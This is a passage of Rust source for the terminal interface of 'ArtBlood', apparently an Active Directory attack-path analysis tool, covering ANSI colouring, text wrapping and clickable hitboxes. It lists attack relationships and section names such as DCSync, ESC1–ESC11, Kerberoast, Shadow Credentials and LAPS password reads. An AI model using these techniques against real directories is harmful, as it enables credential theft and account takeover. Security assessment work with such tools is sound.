                        color: UI_COLOR_HELP_LINK,
                        button: false,
                    });
                }
            }
        }
        push_screen_line_with_spans(&mut out, screen_y, width, &body_line, &style_spans);
    }

    let footer_y = 4 + body_height;
    let status_y = footer_y + 1;
    let clicked_y = status_y + 1;
    push_screen_line(&mut out, footer_y, width, &"-".repeat(width));
    push_screen_line(
        &mut out,
        status_y,
        width,
        &format!(
            "Center: {} | {} | offset {}/{} | focus={} | {}",
            state.center_title,
            state.center_stats.describe(),
            state.center_offset.min(state.center_lines.len()),
            state.center_lines.len(),
            state.focus.map(UiFocus::label).unwrap_or("none"),
            state.message
        ),
    );
    let clicked_label = state.clicked_line.clone();
    for (idx, line) in clicked_footer.iter().enumerate() {
        let y = clicked_y + idx;
        push_screen_line(&mut out, y, width, line);
        state.hitboxes.push(ui_hitbox(
            1,
            width,
            y,
            y,
            UiClickAction::DisplayOnly,
            &clicked_label,
        ));
    }
    let final_y = clicked_y + clicked_footer.len().saturating_sub(1);
    out.push_str(&format!("\x1b[{};1H", final_y.min(height)));
    print!("{out}");
    io::stdout().flush()?;
    Ok(())
}

fn push_screen_line(out: &mut String, y: usize, width: usize, text: &str) {
    let clipped = ui_clip(text, width);
    out.push_str(&format!(
        "\x1b[{y};1H{}{}\x1b[22m\x1b[2K{}",
        UI_ANSI_BG_BLACK,
        ui_ansi_fg(UI_COLOR_DEFAULT),
        ui_colorize_line(&clipped)
    ));
}

fn push_screen_line_with_spans(
    out: &mut String,
    y: usize,
    width: usize,
    text: &str,
    spans: &[UiStyleSpan],
) {
    let clipped = ui_clip(text, width);
    out.push_str(&format!(
        "\x1b[{y};1H{}{}\x1b[22m\x1b[2K",
        UI_ANSI_BG_BLACK,
        ui_ansi_fg(UI_COLOR_DEFAULT)
    ));
    out.push_str(&ui_colorize_line_with_spans(&clipped, spans));
}

fn ui_screen_style_spans(
    spans: &[UiTextSpan],
    column_x1: usize,
    column_width: usize,
) -> Vec<UiStyleSpan> {
    spans
        .iter()
        .filter_map(|span| {
            let color = span.color?;
            if span.x1 > span.x2 || span.x1 > column_width {
                return None;
            }
            let x2 = span.x2.min(column_width);
            Some(UiStyleSpan {
                x1: column_x1 + span.x1.saturating_sub(1),
                x2: column_x1 + x2.saturating_sub(1),
                color,
                button: matches!(
                    &span.action,
                    UiClickAction::ToggleDirectoryObjectFilter(_)
                        | UiClickAction::ToggleAllDirectoryBranches
                ),
            })
        })
        .collect()
}

const UI_HELP_ADDITIONAL_RELATIONSHIPS: &[&str] = &[
    "WriteDacl",
    "AutoEnroll",
    "GetChangesInFilteredSet",
    "TrustedBy",
    "LocalToComputer",
    "AzureMemberOf",
    "AzureAddMembers",
    "AzureAdmin",
    "AzureOwner",
    "AzureContributor",
    "ESC1",
    "ESC2",
    "ESC3",
    "ESC4",
    "ESC5",
    "ESC6",
    "ESC7",
    "ESC8",
    "ESC9",
    "ESC10",
    "ESC11",
];

fn ui_center_help_style_spans(
    state: &UiState,
    content: &str,
    column_x1: usize,
    column_width: usize,
) -> Vec<UiStyleSpan> {
    if !ui_state_shows_help(state) || column_width == 0 || content.trim().is_empty() {
        return Vec::new();
    }
    let trimmed = content.trim();
    let color = if trimmed == state.center_title {
        UI_COLOR_TITLE
    } else if ui_is_section_title(trimmed) {
        UI_COLOR_SECTION
    } else {
        UI_COLOR_HELP_TEXT
    };
    let content_width = ui_display_width(content).min(column_width);
    if content_width == 0 {
        return Vec::new();
    }
    vec![UiStyleSpan {
        x1: column_x1,
        x2: column_x1 + content_width - 1,
        color,
        button: false,
    }]
}

fn ui_right_help_style_spans(
    graph: &Graph,
    state: &UiState,
    content: &str,
    column_x1: usize,
    column_width: usize,
) -> Vec<UiStyleSpan> {
    let trimmed = content.trim();
    if ui_state_shows_check_also(state) && matches!(trimmed, "ArtScan" | "ArtWeb") {
        let content_width = ui_display_width(content).min(column_width);
        if content_width == 0 {
            return Vec::new();
        }
        return vec![UiStyleSpan {
            x1: column_x1,
            x2: column_x1 + content_width - 1,
            color: UI_COLOR_HELP_PROJECT_TITLE,
            button: false,
        }];
    }
    let Some(edge_id) = state.selected_edge else {
        return Vec::new();
    };
    let Some(edge) = graph.edge(edge_id) else {
        return Vec::new();
    };
    if trimmed.is_empty()
        || trimmed == "ABUSE INFORMATION"
        || (trimmed.starts_with('[') && trimmed.ends_with(']'))
    {
        return Vec::new();
    }
    let is_command = content.starts_with("  ");
    let base_color = if is_command {
        UI_COLOR_HELP_COMMAND
    } else {
        UI_COLOR_HELP_TEXT
    };
    let mut matches = Vec::new();
    ui_collect_help_url_matches(content, &mut matches);
    if !is_command {
        let relationship = ui_edge_display_kind(graph, edge_id);
        ui_collect_help_term_matches(
            content,
            &relationship,
            UI_COLOR_HELP_RELATIONSHIP,
            3,
            true,
            &mut matches,
        );
        for term in GENERATED_HELP_RELATIONSHIPS
            .iter()
            .copied()
            .chain(UI_HELP_ADDITIONAL_RELATIONSHIPS.iter().copied())
        {
            ui_collect_help_term_matches(
                content,
                term,
                UI_COLOR_HELP_RELATIONSHIP,
                3,
                true,
                &mut matches,
            );
        }

        for node_id in [edge.src, edge.dst] {
            let name = graph.node_name(node_id);
            ui_collect_help_term_matches(
                content,
                name,
                UI_COLOR_HELP_OBJECT,
                2,
                false,
                &mut matches,
            );
        }
    }

    matches.sort_by(|left, right| {
        left.start
            .cmp(&right.start)
            .then_with(|| right.priority.cmp(&left.priority))
            .then_with(|| (right.end - right.start).cmp(&(left.end - left.start)))
    });
    let mut selected = Vec::new();
    let mut consumed = 0;
    for candidate in matches {
        if candidate.start < consumed {
            continue;
        }
        consumed = candidate.end;
        selected.push(candidate);
    }

    let mut spans = Vec::new();
    let mut cursor = 0;
    for matched in selected {
        if cursor < matched.start {
            ui_push_help_screen_span(
                &mut spans,
                content,
                cursor,
                matched.start,
                column_x1,
                column_width,
                base_color,
            );
        }
        ui_push_help_screen_span(
            &mut spans,
            content,
            matched.start,
            matched.end,
            column_x1,
            column_width,
            matched.color,
        );
        cursor = matched.end;
    }
    if cursor < content.len() {
        ui_push_help_screen_span(
            &mut spans,
            content,
            cursor,
            content.len(),
            column_x1,
            column_width,
            base_color,
        );
    }
    spans
}

fn ui_collect_help_url_matches(content: &str, matches: &mut Vec<UiHelpColorMatch>) {
    let lowercase = content.to_ascii_lowercase();
    let mut cursor = 0;
    while cursor < lowercase.len() {
        let http = lowercase[cursor..].find("http://");
        let https = lowercase[cursor..].find("https://");
        let Some(relative) = [http, https].into_iter().flatten().min() else {
            break;
        };
        let start = cursor + relative;
        let mut end = content[start..]
            .char_indices()
            .find(|(_, ch)| ch.is_whitespace())
            .map_or(content.len(), |(offset, _)| start + offset);
        while end > start
            && content[..end]
                .chars()
                .next_back()
                .is_some_and(|ch| matches!(ch, '.' | ',' | ';' | ':' | '!' | '?' | ')' | ']' | '}'))
        {
            end -= content[..end].chars().next_back().unwrap().len_utf8();
        }
        if end > start {
            matches.push(UiHelpColorMatch {
                start,
                end,
                color: UI_COLOR_HELP_LINK,
                priority: 4,
            });
        }
        cursor = end.max(start + 1);
    }
}

fn ui_collect_help_term_matches(
    content: &str,
    term: &str,
    color: u8,
    priority: u8,
    whole_word: bool,
    matches: &mut Vec<UiHelpColorMatch>,
) {
    if term.is_empty() {
        return;
    }
    let haystack = content.to_ascii_lowercase();
    let needle = term.to_ascii_lowercase();
    let mut cursor = 0;
    while let Some(relative) = haystack[cursor..].find(&needle) {
        let start = cursor + relative;
        let end = start + needle.len();
        let bounded = !whole_word
            || (content[..start]
                .chars()
                .next_back()
                .is_none_or(|ch| !ui_help_word_char(ch))
                && content[end..]
                    .chars()
                    .next()
                    .is_none_or(|ch| !ui_help_word_char(ch)));
        if bounded {
            matches.push(UiHelpColorMatch {
                start,
                end,
                color,
                priority,
            });
        }
        cursor = end.max(start + 1);
    }
}

fn ui_help_word_char(ch: char) -> bool {
    ch.is_alphanumeric() || ch == '_'
}

fn ui_push_help_screen_span(
    spans: &mut Vec<UiStyleSpan>,
    content: &str,
    start: usize,
    end: usize,
    column_x1: usize,
    column_width: usize,
    color: u8,
) {
    if start >= end {
        return;
    }
    let local_x1 = ui_display_width(&content[..start]) + 1;
    if local_x1 > column_width {
        return;
    }
    let local_x2 = ui_display_width(&content[..end]).min(column_width);
    spans.push(UiStyleSpan {
        x1: column_x1 + local_x1 - 1,
        x2: column_x1 + local_x2 - 1,
        color,
        button: false,
    });
}

fn ui_colorize_line_with_spans(text: &str, spans: &[UiStyleSpan]) -> String {
    if spans.is_empty() {
        return ui_colorize_line(text);
    }

    let text_len = ui_display_width(text);
    let mut spans = spans
        .iter()
        .copied()
        .filter(|span| span.x1 <= span.x2 && span.x1 <= text_len)
        .map(|mut span| {
            span.x1 = span.x1.max(1);
            span.x2 = span.x2.min(text_len);
            span
        })
        .filter(|span| span.x1 <= span.x2)
        .collect::<Vec<_>>();
    spans.sort_by_key(|span| (span.x1, span.x2));

    let mut out = String::new();
    let mut cursor = 1;
    for span in spans {
        if span.x2 < cursor {
            continue;
        }
        let start = span.x1.max(cursor);
        if cursor < start {
            ui_push_base(&mut out);
            out.push_str(&ui_colorize_line(ui_display_slice(text, cursor, start - 1)));
        }
        let span_text = ui_display_slice(text, start, span.x2);
        if span.button {
            ui_push_button(&mut out, span_text);
        } else {
            ui_push_fg(&mut out, span.color, span_text);
        }
        cursor = span.x2 + 1;
    }
    if cursor <= text_len {
        ui_push_base(&mut out);
        out.push_str(&ui_colorize_line(ui_display_slice(text, cursor, text_len)));
    }
    out
}

fn ui_display_slice(value: &str, x1: usize, x2: usize) -> &str {
    if x1 > x2 {
        return "";
    }
    let start = ui_display_byte_index(value, x1.saturating_sub(1));
    let end = ui_display_byte_index(value, x2);
    &value[start..end]
}

fn ui_wrap_prefixed_line(prefix: &str, text: &str, width: usize, max_rows: usize) -> Vec<String> {
    let max_rows = max_rows.max(1);
    let continuation = " ".repeat(ui_char_count(prefix));
    let mut remaining = text.trim();
    if remaining.is_empty() {
        return vec![prefix.to_owned()];
    }
    let mut lines = Vec::new();
    for row in 0..max_rows {
        let line_prefix = if row == 0 {
            prefix
        } else {
            continuation.as_str()
        };
        let capacity = width.saturating_sub(ui_char_count(line_prefix)).max(1);
        if ui_char_count(remaining) <= capacity {
            lines.push(format!("{line_prefix}{remaining}"));
            return lines;
        }
        if row + 1 == max_rows {
            let ellipsis = if capacity > 3 { "..." } else { "" };
            let keep = capacity.saturating_sub(ui_char_count(ellipsis));
            let end = ui_byte_index(remaining, keep);
            lines.push(format!("{line_prefix}{}{}", &remaining[..end], ellipsis));
            return lines;
        }
        let split = ui_wrap_split_index(remaining, capacity);
        lines.push(format!("{line_prefix}{}", remaining[..split].trim_end()));
        remaining = remaining[split..].trim_start();
        if remaining.is_empty() {
            break;
        }
    }
    lines
}

fn ui_wrap_split_index(value: &str, capacity: usize) -> usize {
    let max = ui_byte_index(value, capacity);
    value[..max]
        .char_indices()
        .rev()
        .find(|(_, ch)| ch.is_whitespace())
        .map(|(idx, ch)| idx + ch.len_utf8())
        .filter(|idx| *idx > 0)
        .unwrap_or(max)
}

fn ui_hitbox(
    x1: usize,
    x2: usize,
    y1: usize,
    y2: usize,
    action: UiClickAction,
    label: &str,
) -> UiHitbox {
    UiHitbox {
        x1,
        x2,
        y1,
        y2,
        label: label.trim().to_owned(),
        action,
    }
}

fn ui_ansi_fg(color: u8) -> String {
    format!("\x1b[38;5;{color}m")
}

fn ui_ansi_bg(color: u8) -> String {
    format!("\x1b[48;5;{color}m")
}

fn ui_push_fg(out: &mut String, color: u8, text: &str) {
    if text.is_empty() {
        return;
    }
    out.push_str(&ui_ansi_fg(color));
    out.push_str(text);
}

fn ui_push_base(out: &mut String) {
    out.push_str(UI_ANSI_BG_BLACK);
    out.push_str(&ui_ansi_fg(UI_COLOR_DEFAULT));
    out.push_str("\x1b[22m");
}

fn ui_push_bold_fg(out: &mut String, color: u8, text: &str) {
    if text.is_empty() {
        return;
    }
    out.push_str("\x1b[1m");
    ui_push_fg(out, color, text);
    out.push_str("\x1b[22m");
}

fn ui_push_button(out: &mut String, text: &str) {
    out.push_str("\x1b[1m");
    out.push_str(&ui_ansi_bg(UI_COLOR_BUTTON_BG));
    ui_push_fg(out, 15, text);
    ui_push_base(out);
}

fn ui_push_clear_button(out: &mut String) {
    ui_push_fg(out, UI_COLOR_MUTED, "[");
    out.push_str("\x1b[1m");
    ui_push_fg(out, UI_COLOR_ERROR, "X");
    out.push_str("\x1b[22m");
    ui_push_fg(out, UI_COLOR_MUTED, "]");
}

fn ui_colorize_line(text: &str) -> String {
    let trimmed = text.trim();
    if trimmed.is_empty() {
        let mut out = String::new();
        ui_push_fg(&mut out, UI_COLOR_MUTED, text);
        return out;
    }
    if trimmed.chars().all(|ch| ch == '-') {
        let mut out = String::new();
        ui_push_fg(&mut out, UI_COLOR_BORDER, text);
        return out;
    }
    if text.starts_with("ArtBlood UI") {
        return ui_colorize_header_line(text);
    }
    if text.starts_with("Query: ") || text.starts_with("Custom query name: ") {
        return ui_colorize_query_line(text);
    }
    if text.starts_with("Center: ") {
        return ui_colorize_status_line(text);
    }
    ui_colorize_column_line(text)
}

fn ui_colorize_header_line(text: &str) -> String {
    let mut out = String::new();
    for (idx, part) in text.split(" | ").enumerate() {
        if idx > 0 {
            ui_push_fg(&mut out, UI_COLOR_BORDER, " | ");
        }
        if idx == 0 {
            ui_push_bold_fg(&mut out, UI_COLOR_TITLE, part);
        } else {
            out.push_str(&ui_colorize_segment(part));
        }
    }
    out
}

fn ui_colorize_query_line(text: &str) -> String {
    let mut out = String::new();
    let (label, rest) = if let Some(rest) = text.strip_prefix("Query: ") {
        ("Query:", rest)
    } else if let Some(rest) = text.strip_prefix("Custom query name: ") {
        ("Custom query name:", rest)
    } else {
        return ui_colorize_column_line(text);
    };
    ui_push_bold_fg(&mut out, UI_COLOR_SECTION, label);
    ui_push_fg(&mut out, UI_COLOR_DEFAULT, " ");
    let button_labels = [
        "[▶RUN QUERY]",
        "[ADD TO CUSTOM QUERIES]",
        "[SAVE]",
        "[CANCEL]",
        "[🩸BLOOD🩸]",
    ];
    let mut remainder = rest;
    loop {
        let next = button_labels
            .iter()
            .filter_map(|label| remainder.find(label).map(|position| (position, *label)))
            .min_by_key(|(position, _)| *position);
        let Some((position, label)) = next else {
            out.push_str(&ui_colorize_value(remainder));
            break;
        };
        out.push_str(&ui_colorize_value(&remainder[..position]));
        ui_push_button(&mut out, label);
        remainder = &remainder[position + label.len()..];
    }
    out
}

fn ui_colorize_status_line(text: &str) -> String {
    let mut out = String::new();
    for (idx, part) in text.split(" | ").enumerate() {
        if idx > 0 {
            ui_push_fg(&mut out, UI_COLOR_BORDER, " | ");
        }
        if idx == 0 {
            out.push_str(&ui_colorize_label_value(part));
        } else {
            out.push_str(&ui_colorize_tokens(part));
        }
    }
    out
}

fn ui_colorize_column_line(text: &str) -> String {
    let mut out = String::new();
    for (idx, part) in text.split(" | ").enumerate() {
        if idx > 0 {
            ui_push_fg(&mut out, UI_COLOR_BORDER, " | ");
        }
        out.push_str(&ui_colorize_segment(part));
    }
    out
}

fn ui_colorize_segment(segment: &str) -> String {
    let leading_len = segment.len() - segment.trim_start().len();
    let trimmed_start = &segment[leading_len..];
    let core_len = trimmed_start.trim_end().len();
    let core = &trimmed_start[..core_len];
    let trailing = &trimmed_start[core_len..];
    let mut out = String::new();
    out.push_str(&segment[..leading_len]);
    if core.is_empty() {
        out.push_str(trailing);
        return out;
    }

    if leading_len > 0 && ui_is_prebuilt_search_label(core) {
        ui_push_fg(&mut out, UI_COLOR_DEFAULT, core);
    } else if ui_is_section_title(core) {
        ui_push_bold_fg(&mut out, UI_COLOR_SECTION, core);
    } else if ui_is_center_title(core) {
        ui_push_bold_fg(&mut out, UI_COLOR_TITLE, core);
    } else if let Some(rest) = core.strip_prefix("[💀OWNED💀]") {
        ui_push_button(&mut out, "[💀OWNED💀]");
        out.push_str(&ui_colorize_tokens(rest));
    } else if core.starts_with('[') && core.ends_with(']') {
        ui_push_button(&mut out, core);
    } else if ui_is_warning_line(core) {
        ui_push_fg(&mut out, UI_COLOR_ERROR, core);
    } else if let Some((number, rest)) = ui_numbered_prefix(core) {
        if ui_is_prebuilt_search_label(rest.trim_start()) {
            ui_push_fg(&mut out, UI_COLOR_DEFAULT, core);
        } else {
            ui_push_fg(&mut out, UI_COLOR_NUMBER, number);
            out.push_str(&ui_colorize_tokens(rest));
        }
    } else if core.contains("->") || core.contains("<-") || core.contains("-->") {
        out.push_str(&ui_colorize_tokens(core));
    } else if core.contains(':') {
        out.push_str(&ui_colorize_label_value(core));
    } else {
        out.push_str(&ui_colorize_tokens(core));
    }
    out.push_str(trailing);
    out
}

fn ui_is_section_title(value: &str) -> bool {
    UiPrebuiltSection::is_title(value)
        || matches!(
            value,
            "SEARCH"
                | "PATHFINDING"
                | "PRE-BUILT SEARCHES"
                | "CUSTOM QUERIES"
                | "OBJECT INFORMATION"
                | "ABUSE INFORMATION"
                | "General"
                | "LinuxAbuse"
                | "Windows Abuse"
                | "Opsec"
                | "References"
                | "Modifying the rights"
                | "Adding to the group"
                | "Cleanup"
                | "Targeted Kerberoast"
                | "Force Change Password"
                | "Force Change Password attack"
                | "Shadow Credentials attack"
                | "Targeted Kerberoast attack"
                | "Retrieve LAPS Password"
                | "Resource-Based Constrained Delegation"
                | "DCSync"
                | "Control of the Organizational Unit"
                | "Control of the Organization Unit"
                | "Control of the Container"
                | "Generic Descendent Object Takeover"
                | "Targeted Descendent Object Takeover"
                | "Objects for which ACL inheritance is disabled"
                | "Identity"
                | "Domain Policy"
                | "Directory"
                | "Account"
                | "Password and Kerberos"
                | "Activity"
                | "Computer"
                | "Delegation and Sessions"
                | "Group"
                | "OU"
                | "GPO"
                | "Certificate Template"
                | "Certificate Authority"
                | "Certificate Security"
                | "Azure"
                | "Collection"
                | "Other Properties"
                | "Purpose:"
                | "Layout:"
                | "Query bar buttons:"
                | "Column headers:"
                | "Check also:"
                | "Query examples:"
                | "Left column search:"
                | "Path finding:"
                | "Blood report:"
                | "Pre-built searches:"
                | "Center column results:"
                | "Right column object buttons:"
                | "Right column relationship help:"
                | "Keyboard:"
                | "Properties:"
                | "Outgoing edges:"
                | "Incoming edges:"
                | "autocomplete:"
        )
}

fn ui_is_warning_line(value: &str) -> bool {
    let lower = value.to_ascii_lowercase();
    lower.starts_with("error")
        || lower.starts_with("failed")
        || lower.starts_with("not found")
        || lower.starts_with("no matching")
        || lower.starts_with("no paths")
}

fn ui_numbered_prefix(value: &str) -> Option<(&str, &str)> {
    let dot = value.find(". ")?;
    value[..dot]
        .chars()
        .all(|ch| ch.is_ascii_digit())
        .then_some((&value[..=dot], &value[dot + 1..]))
}

fn ui_colorize_label_value(value: &str) -> String {
    let Some((label, rest)) = value.split_once(':') else {
        return ui_colorize_tokens(value);
    };
    let mut out = String::new();
    ui_push_bold_fg(&mut out, UI_COLOR_SECTION, label);
    ui_push_fg(&mut out, UI_COLOR_BORDER, ":");
    out.push_str(&ui_colorize_value_for_label(label, rest));
    out
}

fn ui_colorize_value_for_label(label: &str, value: &str) -> String {
    let leading_len = value.len() - value.trim_start().len();
    let trimmed_start = &value[leading_len..];
    let core_len = trimmed_start.trim_end().len();
    let core = &trimmed_start[..core_len];
    let trailing = &trimmed_start[core_len..];
    if core.is_empty() {
        return value.to_owned();
    }
    if ui_is_dangerous_truthy_property(label, core) {
        let mut out = String::new();
        out.push_str(&value[..leading_len]);
        ui_push_fg(&mut out, UI_COLOR_ERROR, core);
        out.push_str(trailing);
        return out;
    }
    ui_colorize_value(value)
}

fn ui_colorize_value(value: &str) -> String {
    if let Some(pos) = value.find("[X]") {
        let mut out = String::new();
        out.push_str(&ui_colorize_value(&value[..pos]));
        ui_push_clear_button(&mut out);
        out.push_str(&ui_colorize_value(&value[pos + 3..]));
        return out;
    }
    let leading_len = value.len() - value.trim_start().len();
    let trimmed_start = &value[leading_len..];
    let core_len = trimmed_start.trim_end().len();
    let core = &trimmed_start[..core_len];
    let trailing = &trimmed_start[core_len..];
    let mut out = String::new();
    out.push_str(&value[..leading_len]);
    if core == "<empty>" || core == "<unset>" {
        ui_push_fg(&mut out, UI_COLOR_MUTED, core);
    } else if core.starts_with('[') && core.ends_with(']') {
        out.push_str("\x1b[1m");
        out.push_str(&ui_ansi_bg(UI_COLOR_FOCUS_BG));
        ui_push_fg(&mut out, 15, core);
        ui_push_base(&mut out);
    } else if core.contains("-->") || core.contains("->") || core.contains("<-") {
        out.push_str(&ui_colorize_tokens(core));
    } else {
        ui_push_fg(&mut out, ui_stable_value_color(core), core);
    }
    out.push_str(trailing);
    out
}

fn ui_stable_value_color(value: &str) -> u8 {
    let lower = value.to_ascii_lowercase();
    if lower == "true" {
        return UI_COLOR_TRUE;
    }
    if lower == "false" || lower == "never" {
        return UI_COLOR_DEFAULT;
    }
    if value.parse::<i64>().is_ok() || value.parse::<u64>().is_ok() || value.starts_with("S-1-") {
        return UI_COLOR_NUMBER;
    }
    if ui_is_node_kind_token(value) {
        return UI_COLOR_SECTION;
    }
    UI_COLOR_OBJECT
}

fn ui_is_dangerous_truthy_property(label: &str, value: &str) -> bool {
    if !matches!(
        value.trim().to_ascii_lowercase().as_str(),
        "true" | "1" | "yes" | "y"
    ) {
        return false;
    }
    let key = normalize_prop_key(label.trim());
    key.contains("unconstraineddelegation")
        || key.contains("highvalue")
        || key.contains("dontreqpreauth")
        || key.contains("donotrequirepreauthentication")
        || key.contains("hasspn")
        || key.contains("pwdneverexpires")
        || key.contains("passwordneverexpires")
        || key.contains("passwordnotreqd")
        || key.contains("passwordnotrequired")
        || key.contains("trustedtoauth")
        || key.contains("trustedfordelegation")
        || key.contains("allowstodelegate")
        || key.contains("allowedtodelegate")
        || key.contains("allowedtoact")
        || key.contains("admincount")
        || key.contains("owned")
        || key.contains("tierzero")
        || key.contains("markedsensitive")
        || key.contains("sensitive")
        || key.contains("haslaps")
        || key.contains("laps")
        || key.contains("kerberoastable")
        || key.contains("asreproastable")
}

fn ui_colorize_tokens(value: &str) -> String {
    if let Some(pos) = value.find("[!!]") {
        let mut out = String::new();
        out.push_str(&ui_colorize_tokens(&value[..pos]));
        ui_push_owned_marker(&mut out);
        out.push_str(&ui_colorize_tokens(&value[pos + 4..]));
        return out;
    }
    if value.contains('@') {
        return ui_colorize_object_spans(value);
    }
    ui_colorize_basic_tokens(value)
}

fn ui_push_owned_marker(out: &mut String) {
    ui_push_fg(out, UI_COLOR_MUTED, "[");
    out.push_str("\x1b[1m");
    ui_push_fg(out, UI_COLOR_ERROR, "!!");
    out.push_str("\x1b[22m");
    ui_push_fg(out, UI_COLOR_MUTED, "]");
}

fn ui_colorize_basic_tokens(value: &str) -> String {
    let mut out = String::new();
    let mut token = String::new();
    for ch in value.chars() {
        if ui_is_token_char(ch) {
            token.push(ch);
        } else {
            ui_flush_color_token(&mut out, &mut token);
            ui_push_symbol(&mut out, ch);
        }
    }
    ui_flush_color_token(&mut out, &mut token);
    out
}

fn ui_colorize_object_spans(value: &str) -> String {
    let mut out = String::new();
    let mut cursor = 0;
    while let Some(relative_at) = value[cursor..].find('@') {
        let at = cursor + relative_at;
        let span_start = ui_object_span_start(value, at);
        let span_end = ui_object_span_end(value, at);
        if span_start > cursor {
            out.push_str(&ui_colorize_basic_tokens(&value[cursor..span_start]));
        }
        ui_push_fg(&mut out, UI_COLOR_OBJECT, &value[span_start..span_end]);
        cursor = span_end;
    }
    if cursor < value.len() {
        out.push_str(&ui_colorize_basic_tokens(&value[cursor..]));
    }
    out
}

fn ui_object_span_start(value: &str, at: usize) -> usize {
    let mut start = at;
    while start > 0 {
        let Some((prev_idx, prev_ch)) = value[..start].char_indices().next_back() else {
            break;
        };
        if matches!(prev_ch, '<' | '>' | '[' | ']' | '(' | ')' | ',' | ';' | ':') {
            break;
        }
        start = prev_idx;
    }
    if let Some(pos) = value[start..at].rfind(". ") {
        start += pos + 2;
    }
    while start < at {
        let Some(ch) = value[start..].chars().next() else {
            break;
        };
        if !ch.is_whitespace() {
            break;
        }
        start += ch.len_utf8();
    }
    ui_skip_leading_object_prefix(value, &mut start, at, |token| {
        token.chars().all(|ch| ch.is_ascii_digit())
    });
    ui_skip_leading_object_prefix(value, &mut start, at, ui_is_edge_kind_token);
    start
}

fn ui_skip_leading_object_prefix(
    value: &str,
    start: &mut usize,
    at: usize,
    predicate: impl Fn(&str) -> bool,
) {
    let prefix = &value[*start..at];
    if let Some(first_word_len) = prefix.find(char::is_whitespace) {
        let first_word = &prefix[..first_word_len];
        if predicate(first_word) {
            *start += first_word_len;
            while *start < at {
                let Some(ch) = value[*start..].chars().next() else {
                    break;
                };
                if !ch.is_whitespace() {
                    break;
                }
                *start += ch.len_utf8();
            }
        }
    }
}

fn ui_object_span_end(value: &str, at: usize) -> usize {
    let mut end = at;
    for (idx, ch) in value[at..].char_indices() {
        if idx > 0
            && (ch.is_whitespace()
                || matches!(ch, '<' | '>' | '[' | ']' | '(' | ')' | ',' | ';' | ':'))
        {
            break;
        }
        end = at + idx + ch.len_utf8();
    }
    end
}

fn ui_is_token_char(ch: char) -> bool {
    ch.is_ascii_alphanumeric() || matches!(ch, '@' | '_' | '.' | '$' | '=' | '/' | '\\')
}

fn ui_flush_color_token(out: &mut String, token: &mut String) {
    if token.is_empty() {
        return;
    }
    let color = ui_token_color(token);
    ui_push_fg(out, color, token);
    token.clear();
}

fn ui_push_symbol(out: &mut String, ch: char) {
    match ch {
        '-' | '<' | '>' => ui_push_fg(out, UI_COLOR_BORDER, &ch.to_string()),
        '[' | ']' | '(' | ')' => ui_push_fg(out, UI_COLOR_MUTED, &ch.to_string()),
        ':' | ',' | ';' => ui_push_fg(out, UI_COLOR_BORDER, &ch.to_string()),
        _ => out.push(ch),
    }
}

fn ui_token_color(token: &str) -> u8 {
    let lower = token.to_ascii_lowercase();
    if lower == "true" {
        return UI_COLOR_TRUE;
    }
    if lower == "false" || lower == "never" {
        return UI_COLOR_FALSE;
    }
    if lower == "error" || lower == "failed" {
        return UI_COLOR_ERROR;
    }
    if token.parse::<i64>().is_ok() || token.parse::<u64>().is_ok() {
        return UI_COLOR_NUMBER;
    }
    if ui_is_edge_kind_token(token) {
        return UI_COLOR_RELATION;
    }
    if ui_is_node_kind_token(token) {
        return UI_COLOR_SECTION;
    }
    if token.contains('@')
        || token.starts_with("CN=")
        || token.starts_with("OU=")
        || token.starts_with("DC=")
        || token.starts_with("S=")
        || token.ends_with(".HTB")
        || token.ends_with(".LOCAL")
    {
        return UI_COLOR_OBJECT;
    }
    UI_COLOR_DEFAULT
}

fn ui_is_prebuilt_search_label(value: &str) -> bool {
    ui_prebuilt_searches()
        .iter()
        .any(|search| search.title.starts_with(value) || value.starts_with(search.title))
}

fn ui_is_center_title(value: &str) -> bool {
    matches!(
        value,
        "Welcome"
            | "Help"
            | "Error"
            | "Blood Report"
            | "Pre-built Searches"
            | "Map OU structure"
            | "Graph Statistics"
            | "Query Nodes"
            | "Query Edges"
            | "Query Paths"
    ) || value.starts_with("Search results for ")
        || value.starts_with("Selected ")
        || value.starts_with("Path ")
}

fn ui_is_node_kind_token(token: &str) -> bool {
    matches!(
        token,
        "User"
            | "Group"
            | "Computer"
            | "Domain"
            | "OU"
            | "GPO"
            | "Container"
            | "CertTemplate"
            | "EnterpriseCA"
            | "RootCA"
            | "AIACA"
            | "NTAuthStore"
            | "AzureUser"
            | "AzureGroup"
            | "AzureApp"
            | "AzureServicePrincipal"
            | "AzureRole"
            | "AzureTenant"
            | "Unknown"
    )
}

fn ui_is_edge_kind_token(token: &str) -> bool {
    matches!(
        token,
        "MemberOf"
            | "AdminTo"
            | "HasSession"
            | "GenericAll"
            | "GenericWrite"
            | "WriteDacl"
            | "WriteOwner"
            | "Owns"
            | "AddMember"
            | "ForceChangePassword"
            | "AllowedToDelegate"
            | "AllowedToAct"
            | "CanRDP"
            | "CanPSRemote"
            | "ExecuteDCOM"
            | "Contains"
            | "GpLink"
            | "ReadLAPSPassword"
            | "SyncLAPSPassword"
            | "AddAllowedToAct"
            | "AddKeyCredentialLink"
            | "DumpSMSAPassword"
            | "SQLAdmin"
            | "Enroll"
            | "AutoEnroll"
            | "ManageCA"
            | "ManageCertificates"
            | "ESC1"
            | "ESC2"
            | "ESC3"
            | "ESC4"
            | "ESC5"
            | "ESC6"
            | "ESC7"
            | "ESC8"
            | "ESC9"
            | "ESC10"
            | "ESC11"
            | "AzureMemberOf"
            | "AzureAddMembers"
            | "AzureAdmin"
            | "AzureOwner"
            | "AzureContributor"
            | "AllExtendedRights"
            | "GetChanges"
            | "GetChangesAll"
            | "GetChangesInFilteredSet"
            | "HasSIDHistory"
            | "SameForestTrust"
            | "CrossForestTrust"
            | "TrustedBy"
            | "OwnsLimitedRights"
            | "AddSelf"
            | "ReadGMSAPassword"
            | "WriteSPN"
            | "MemberOfLocalGroup"
            | "LocalToComputer"
            | "ClaimSpecialIdentity"
            | "WriteAccountRestrictions"
            | "WriteOwnerRaw"
            | "WriteGPLink"
    )
}

fn terminal_size() -> (usize, usize) {
    let tty_size = terminal_ioctl_size();
    let width = terminal_env_dimension("ARTBLOOD_UI_COLUMNS")
        .or_else(|| tty_size.map(|(cols, _)| cols))
        .or_else(|| terminal_env_dimension("COLUMNS"))
        .or_else(|| terminal_command_number("tput", &["cols"]))
        .unwrap_or(160)
        .max(80);
    let height = terminal_env_dimension("ARTBLOOD_UI_ROWS")
        .or_else(|| tty_size.map(|(_, rows)| rows))
        .or_else(|| terminal_env_dimension("LINES"))
        .or_else(|| terminal_command_number("tput", &["lines"]))
        .unwrap_or(42)
        .max(20);
    (width, height)
}

fn terminal_env_dimension(name: &str) -> Option<usize> {
    std::env::var(name)
